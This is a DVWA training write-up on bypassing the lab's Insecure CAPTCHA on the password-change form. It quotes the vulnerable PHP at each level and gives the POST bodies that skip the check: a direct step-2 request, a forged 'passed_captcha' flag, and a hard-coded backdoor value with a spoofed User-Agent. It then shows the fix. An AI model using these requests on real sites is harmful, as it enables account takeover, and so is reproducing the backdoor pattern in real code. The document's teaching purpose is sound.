# Insecure CAPTCHA (DVWA Writeup)

| | |
|---|---|
| **Vulnerability** | Insecure CAPTCHA |
| **OWASP** | A07:2021 – Identification and Authentication Failures |
| **Levels** | Low, Medium, High, and the Impossible fix |
| **Tools** | A web browser |
| **You will learn** | How a broken "are you human" check can be skipped |

## The idea

A CAPTCHA is meant to prove a **human** is doing an action — here, changing the password. DVWA uses Google reCAPTCHA, but it is bolted on so badly that you can get the password change through without ever solving it.

Log in as `admin` / `password`, set the level in **DVWA Security**, then look at the password-change form.

> This module needs reCAPTCHA keys configured in DVWA to run end to end. The bypasses below come straight from the code — they skip the CAPTCHA, so they don't depend on the keys.

## Low

The change happens in **two steps**. Step 1 checks the CAPTCHA; step 2 updates the password — and step 2 never checks the CAPTCHA again:

```php
if( $_POST['step'] == '2' ) {
    // no CAPTCHA check here, just:
    $insert = "UPDATE users SET password = '...' WHERE user = '" . dvwaCurrentUser() . "';";
    $html .= "Password Changed.";
}
```

So skip step 1 entirely. Send a request that goes **straight to step 2**:

```
step=2&password_new=hacked&password_conf=hacked&Change=Change
```

The password changes with no CAPTCHA.

## Medium

Medium's step 2 trusts a hidden field, `passed_captcha=true`, that the page itself added after step 1. But you can send that field yourself:

```
step=2&passed_captcha=true&password_new=hacked&password_conf=hacked&Change=Change
```

A flag the client sends is not proof of anything.

## High

High has a hard-coded **backdoor**. It accepts the CAPTCHA if the response equals a secret string *and* the User-Agent is `reCAPTCHA`:

```php
if ( $resp || ( $_POST['g-recaptcha-response'] == 'hidd3n_valu3'
                && $_SERVER['HTTP_USER_AGENT'] == 'reCAPTCHA' ) ) { ... change password ... }
```

So send those two:

```
g-recaptcha-response=hidd3n_valu3     (and header)  User-Agent: reCAPTCHA
password_new=hacked&password_conf=hacked&Change=Change
```

Both halves of the "secret" are sitting in the source code, so anyone reading it walks right in.

## The fix — Impossible

```php
checkToken( $_REQUEST['user_token'], $_SESSION['session_token'], 'index.php' );
$resp = recaptcha_check_answer( ... );
if( !$resp ) { ...fail... }
else {
    // verify the CURRENT password, then change it — all in one request
}
```

The CAPTCHA is checked on the **same** request that changes the password (no two-step gap, no trusting a client flag, no backdoor), and it also asks for the current password and a CSRF token.

## Common mistakes

- **Submitting step 1 like a normal user.** The bug is jumping to step 2 and skipping the check.
- **Trusting `passed_captcha`.** It's a value the client sends — set it yourself.

## Practice

Read the three source files side by side. Low skips the check, Medium trusts a flag, High hides a password in the code. Which mistake would be easiest to make by accident in a real app?

---

[← File Upload](../file-upload/README.md) | [All DVWA writeups](../README.md) | [SQL Injection →](../sql-injection/README.md)
